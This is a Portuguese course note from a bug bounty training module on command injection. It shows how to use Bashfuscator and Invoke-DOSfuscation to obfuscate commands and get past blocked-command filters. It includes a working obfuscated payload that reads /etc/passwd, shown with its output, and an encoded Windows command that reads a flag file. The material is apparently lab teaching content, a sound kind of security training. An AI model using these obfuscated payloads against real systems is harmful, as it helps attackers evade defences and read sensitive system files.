---
tipo: curso
notion_id: 1c3b843c69aa811999d1c54f54620dd1
fonte_url: https://app.notion.com/p/1c3b843c69aa811999d1c54f54620dd1
titulo_original: Evasion Tools
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Command Injections
- Command Injection Notes
tags_originais:
- Filter Evasion
ultima_edicao_origem: '2025-03-27T17:42:17.479Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Command Injections/Command Injection Notes/Evasion Tools 1c3b843c69aa811999d1c54f54620dd1.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: Command Injections
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Evasion Tools

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Command Injections|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: Filter Evasion
Página: 10

### **Contornando Filtros de Comandos Bloqueados com Ferramentas de Ofuscação**

Quando lidamos com ferramentas de segurança avançadas, pode ser que não consigamos usar técnicas básicas de ofuscação manual. Nesses casos, pode ser mais eficiente recorrer a ferramentas de ofuscação automatizadas. Nesta seção, discutiremos alguns exemplos desses tipos de ferramentas, uma para Linux e outra para Windows.

### **Linux (Bashfuscator)**

Uma ferramenta útil para ofuscar comandos Bash é o **Bashfuscator**. Podemos clonar o repositório do GitHub e, em seguida, instalar suas dependências da seguinte forma:

```bash
Gabriel D@htb[/htb]$ git clone https://github.com/Bashfuscator/Bashfuscator
Gabriel D@htb[/htb]$ cd Bashfuscator
Gabriel D@htb[/htb]$ pip3 install setuptools==65
Gabriel D@htb[/htb]$ python3 setup.py install --user
```

Uma vez que a ferramenta esteja configurada, podemos começar a usá-la a partir do diretório `./bashfuscator/bin/`. Existem várias opções que podemos usar com a ferramenta para ajustar o comando ofuscado final, como mostrado no menu de ajuda `-h`:

```bash
Gabriel D@htb[/htb]$ cd ./bashfuscator/bin/
Gabriel D@htb[/htb]$ ./bashfuscator -h

usage: bashfuscator [-h] [-l] ...SNIP...

optional arguments:
  -h, --help            show this help message and exit

Program Options:
  -l, --list            List all the available obfuscators, compressors, and encoders
  -c COMMAND, --command COMMAND
                        Command to obfuscate
...SNIP...
```

Podemos começar simplesmente fornecendo o comando que desejamos ofuscar com a flag `-c`:

```bash
Gabriel D@htb[/htb]$ ./bashfuscator -c 'cat /etc/passwd'

[+] Mutators used: Token/ForCode -> Command/Reverse
[+] Payload:
 ${*/+27\[X\(} ...SNIP...  ${*~}
[+] Payload size: 1664 characters
```

No entanto, executar a ferramenta dessa forma pode escolher aleatoriamente uma técnica de ofuscação, o que pode gerar um comando com comprimento variado, desde algumas centenas de caracteres até mais de um milhão! Podemos usar algumas das flags do menu de ajuda para produzir um comando ofuscado mais curto e simples:

```bash
Gabriel D@htb[/htb]$ ./bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1

[+] Mutators used: Token/ForCode
[+] Payload:
eval "$(W0=(w \  t e c p s a \/ d);for Ll in 4 7 2 1 8 3 2 4 8 5 7 6 6 0 9;{ printf %s "${W0[$Ll]}";};)"
[+] Payload size: 104 characters
```

Agora podemos testar o comando gerado com `bash -c ''` para verificar se ele executa o comando pretendido:

```bash
Gabriel D@htb[/htb]$ bash -c 'eval "$(W0=(w \  t e c p s a \/ d);for Ll in 4 7 2 1 8 3 2 4 8 5 7 6 6 0 9;{ printf %s "${W0[$Ll]}";};)"'

root:x:0:0:root:/root:/bin/bash
...SNIP...
```

Podemos ver que o comando ofuscado funciona, parecendo completamente ofuscado e não se assemelhando ao comando original. Observamos que a ferramenta utiliza várias técnicas de ofuscação, incluindo as que discutimos anteriormente e muitas outras.

### **Exercício:**

Tente testar o comando acima em nossa aplicação web para ver se ele pode contornar com sucesso os filtros. Se não funcionar, você consegue adivinhar o motivo? E consegue fazer a ferramenta gerar um payload funcional?

### **Windows (DOSfuscation)**

Há também uma ferramenta muito semelhante que podemos usar para Windows chamada **DOSfuscation**. Ao contrário do Bashfuscator, esta é uma ferramenta interativa, na qual a executamos uma vez e interagimos com ela para obter o comando ofuscado desejado. Podemos clonar a ferramenta do GitHub e, em seguida, invocá-la através do PowerShell da seguinte forma:

```powershell
PS C:\htb> git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
PS C:\htb> cd Invoke-DOSfuscation
PS C:\htb> Import-Module .\Invoke-DOSfuscation.psd1
PS C:\htb> Invoke-DOSfuscation
```

Podemos então usar o comando `help` para ver um exemplo de como a ferramenta funciona:

```powershell
Invoke-DOSfuscation> help

HELP MENU :: Available options shown below:
[*]  Tutorial of how to use this tool             TUTORIAL
...SNIP...

Choose one of the below options:
[*] BINARY      Obfuscated binary syntax for cmd.exe & powershell.exe
[*] ENCODING    Environment variable encoding
[*] PAYLOAD     Obfuscated payload via DOSfuscation
```

Podemos usar o tutorial para ver um exemplo de como a ferramenta funciona. Quando estiver pronto, podemos começar a usar a ferramenta da seguinte forma:

```powershell
Invoke-DOSfuscation> SET COMMAND type C:\Users\htb-student\Desktop\flag.txt
Invoke-DOSfuscation> encoding
Invoke-DOSfuscation\Encoding> 1

...SNIP...
Result:
typ%TEMP:~-3,-2% %CommonProgramFiles:~17,-11%:\Users\h%TMP:~-13,-12%b-stu%SystemRoot:~-4,-3%ent%TMP:~-19,-18%%ALLUSERSPROFILE:~-4,-3%esktop\flag.%TMP:~-13,-12%xt
```

Finalmente, podemos tentar executar o comando ofuscado no CMD e vemos que ele funciona como esperado:

```
C:\htb> typ%TEMP:~-3,-2% %CommonProgramFiles:~17,-11%:\Users\h%TMP:~-13,-12%b-stu%SystemRoot:~-4,-3%ent%TMP:~-19,-18%%ALLUSERSPROFILE:~-4,-3%esktop\flag.%TMP:~-13,-12%xt

test_flag
```

**Dica:** Se você não tiver acesso a uma VM Windows, pode executar o código acima em uma VM Linux através do `pwsh`. Execute `pwsh` e, em seguida, siga o mesmo comando acima. Esta ferramenta está instalada por padrão na sua instância do `Pwnbox`. Você também pode encontrar instruções de instalação [neste link](https://github.com/danielbohannon/Invoke-DOSfuscation).

Para mais informações sobre métodos avançados de ofuscação, consulte o módulo **Secure Coding 101: JavaScript**, que cobre métodos avançados de ofuscação que podem ser utilizados em vários ataques, incluindo os que cobrimos neste módulo.
